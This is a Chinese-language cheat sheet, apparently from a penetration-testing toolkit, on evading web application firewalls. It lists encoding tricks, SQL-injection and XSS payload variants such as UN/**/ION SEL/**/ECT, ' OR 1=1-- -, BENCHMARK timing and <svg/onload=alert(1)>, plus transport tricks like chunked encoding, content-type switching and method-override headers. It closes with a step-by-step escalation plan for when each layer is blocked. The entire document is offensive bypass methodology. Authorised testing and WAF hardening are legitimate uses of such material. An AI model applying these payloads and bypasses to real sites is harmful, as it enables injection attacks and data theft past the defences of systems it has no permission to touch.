# 编码与语法层

## 编码层

| 手法 | 示例 |
| --- | --- |
| URL 单/双编码 | `'` → `%27` → `%2527` |
| Unicode / 全角 | `＜script＞`、`<script>`（JSON 体） |
| 大小写 | `<ScRiPt>`、`SeLeCt` |
| 注释拆词 | `UN/**/ION`、`SEL/**/ECT`、`<scr<!-- -->ipt>` |
| 空白替代 | `%09` `%0a` `%0d` `%a0` `/**/` `+` |
| 关键字拆分 | `<scr<script>ipt>`、`COALESCE` 替 `IF` |
| 实体/编码 | `&#x3c;` `&lt;`（若二次解码）、`base64`（若后端解码） |
| 参数污染 | `id=1&id=2`、`id=1&id[]=2` |
| 换分隔符 | `;` → `%3b`、`&&` → `%26%26` |

判定：只改编码后原 payload 通过，且重复三次；不要同时改编码与语法。

## 语法层

### SQL

```text
UNION SELECT          →  UN/**/ION SEL/**/ECT、UNION ALL SELECT
' OR 1=1-- -          →  %27%20OR%201%3D1--%20-、' || '1'='1
SLEEP(5)              →  BENCHMARK(1000000,MD5('a'))、GET_LOCK('a',3)、重查询
SUBSTR                →  MID / LEFT / SUBSTRING_INDEX
information_schema    →  mysql.innodb_table_stats、sys.schema_table_statistics、pg_class
=                     →  LIKE / BETWEEN / IN / STRCMP / REGEXP
```

### XSS

```text
<script>alert(1)</script>  →  <ScRiPt>、<scr<script>ipt>、<svg/onload=alert(1)>
onerror                    →  onpointerover、onanimationstart、ontoggle
alert                      →  confirm、prompt、print、console.log、eval(atob(...))
href="javascript:..."      →  java\tscript:、&#x6a;avascript:、data:text/html,...
```

## 传输层

| 手法 | 用法 |
| --- | --- |
| Content-Type 切换 | form → JSON → multipart；把 payload 放 filename/字段名 |
| JSON 嵌套 | `{"a":{"b":["payload"]}}`；`\u` 转义 |
| 分块传输 | `Transfer-Encoding: chunked` 切分 payload |
| HTTP/2 | 单包、H2 降级（见 `rift-smuggle`） |
| 参数位置 | query → body → header → cookie；后端只校验其中一处 |
| 方法/覆盖头 | `X-HTTP-Method-Override`、`X-Original-URL` |

## 判定

- 一次只改一个变量，记录通过的那一个
- 通过的请求要能复放；偶发通过不算
- 记录被拦时的响应指纹（状态码、响应头、body 关键字）

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 编码层全拦 | 转语法层 |
| 语法层全拦 | 转传输层（Content-Type/分块/H2） |
| 传输层全拦 | 转行为层（`behavior.md`） |
| 只有部分路径被拦 | 找规则覆盖不到的参数位置 |
